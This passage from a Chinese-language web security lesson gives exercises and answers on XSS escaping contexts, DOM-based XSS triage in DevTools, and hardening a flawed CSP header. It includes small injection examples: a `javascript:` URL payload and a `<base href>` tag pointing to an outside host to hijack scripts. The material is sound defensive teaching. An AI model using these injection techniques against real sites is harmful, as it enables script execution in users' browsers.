   - **原因**：如果输入为 `javascript:print()`，其中不包含 `& < > " '` 中任何一个字符，`escapeHtml` 会原封不动放行。当用户点击链接时，浏览器 URL 解析器识别出 `javascript:` 伪协议并直接执行脚本。
   - **修复方案**：在输出到 `href` 之前必须增加 **URL 协议白名单校验**（仅允许 `http:`、`https:` 或受控相对路径），然后再做 HTML 属性转义。
3. **位置 C（内联事件处理器属性上下文）——不安全**：
   - **原因**：根据浏览器解析顺序，HTML 解析器会**先**将 `onclick="..."` 属性中的 HTML 实体 `&#x27;` 解码还原为真实单引号 `'`，然后才把解码后的字符串 `greet('...')` 送给 JavaScript 引擎执行。因此仅靠 `escapeHtml` 无法防止单引号闭合原有 JS 字符串字面量。
   - **修复方案**：最佳实践是**彻底避免在内联 `on*` 属性中拼接动态数据**。改用 HTML `data-*` 属性承载经 `escapeHtml` 编码的数据，再在独立脚本中用 `addEventListener` 读取：
     ```html
     <button id="greet-btn" data-user="经过escapeHtml编码的用户名">打招呼</button>
     <script nonce="...">
       document.getElementById('greet-btn').addEventListener('click', (e) => {
         greet(e.currentTarget.dataset.user);
       });
     </script>
     ```

</details>

### 练习 2：利用 DevTools 判定漏洞类型与排查路径
你在参与一项合法授权的 Web 应用审计时，在页面搜索框输入唯一探针 `canary8821` 并按下回车，页面 URL 变为 `https://target.local/search#q=canary8821`，同时页面正文立刻显示出 `未找到与 canary8821 相关的商品`。但当你打开 DevTools 的 `Network` 面板查看 `/search` 原始 HTML 响应体时，却完全搜不到 `canary8821`。
请回答：
1. 这最可能属于哪一种 XSS 排查方向？为什么服务端响应里没有 `canary8821`？
2. 接下来你在 Chrome DevTools 中应该采取哪两个具体步骤来定位渲染该文案的前端 JS 代码？

<details>
<summary>点击查看参考答案与解析</summary>

1. **归属方向与原因**：
   这属于典型的 **DOM-based XSS（DOM 型）**数据流。因为参数位于 URL 的 `#` 片段（`location.hash`）之后，按照 HTTP/URL 协议规范，浏览器在向服务器发送 HTTP 请求时**绝不会把 `#` 及其后面的片段发给服务端**，因此服务端原始响应中根本不可能包含 `canary8821`；该内容必定是由前端 JavaScript 读取 `location.hash` 后动态写入 DOM 的。
2. **DevTools 逆向定位步骤**：
   - **步骤一（DOM 断点追踪写入栈）**：在 `Elements` 面板中找到包含 `未找到与 canary8821 相关的商品` 的父容器节点，右键选择 **Break on → Subtree modifications**，然后修改 URL Hash 或刷新触发渲染，浏览器会在修改 DOM 的那一行 JS 代码处自动断下，直接通过右侧 `Call Stack` 回溯完整调用链。
   - **步骤二（全局源码搜索与 Sink 确认）**：在 `Sources` 面板按 `Ctrl+Shift+F` 全局搜索 `location.hash`、`未找到与` 或 `.innerHTML`，确认该容器究竟使用了安全的 `textContent` 赋值还是危险的 `innerHTML` / `insertAdjacentHTML` 赋值。

</details>

### 练习 3：审查一份存在缺陷的 CSP 策略
某开发团队为防御 XSS，在生产环境全站添加了如下 HTTP 响应头：

```http
Content-Security-Policy: script-src 'self' 'unsafe-inline' https://cdn.example.net;
```

请从纵深防御视角，指出该策略中至少 **3 处** 严重安全缺陷，并给出一份加固后的改进版本。

<details>
<summary>点击查看参考答案与解析</summary>

**存在的 3 处以上关键缺陷**：
1. **包含 `'unsafe-inline'`**：这直接允许页面执行任意内联 `<script>` 块以及 `onerror`/`onload` 等内联事件处理器，相当于让 CSP 防御 XSS 的核心能力形同虚设。
2. **缺少 `base-uri` 指令**：未限制 `<base>` 标签，一旦存在 HTML 注入，攻击者可插入 `<base href="https://untrusted.test/">`，把所有使用相对路径引入的同源脚本（如 `<script src="/js/app.js">`）劫持到外部服务器。
3. **缺少 `object-src 'none'` 与 `default-src` 兜底**：既未禁用 `<object>`/`<embed>` 等插件对象加载，也未约束 `img-src`/`connect-src` 等其他资源加载与数据外发通道（无法有效缓解悬空标记注入）。
4. **整站放行第三方 CDN 域 `https://cdn.example.net`**：如果该公共 CDN 托管了旧版包含客户端模板/JSONP 端点的脚本，往往会成为合法脚本白名单绕过点（更安全的方式是结合 `nonce` + `'strict-dynamic'`，或仅精确放行特定文件路径并配合 SRI 完整性校验 `integrity="..."`）。

**加固后的推荐 CSP 策略**：
```http
Content-Security-Policy: default-src 'self'; script-src 'nonce-<每次请求随机生成>' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none';
```

</details>

<!-- NEXT_STEP_NAV_START -->
---

> ⬅️ 上一课：[访问控制漏洞与权限提升](./07-access-control.md) ｜ 📖 [本课目录](./README.md) ｜ ➡️ 下一课：[基于 DOM 的客户端漏洞、污点流分析与防御](./14-dom-based.md)
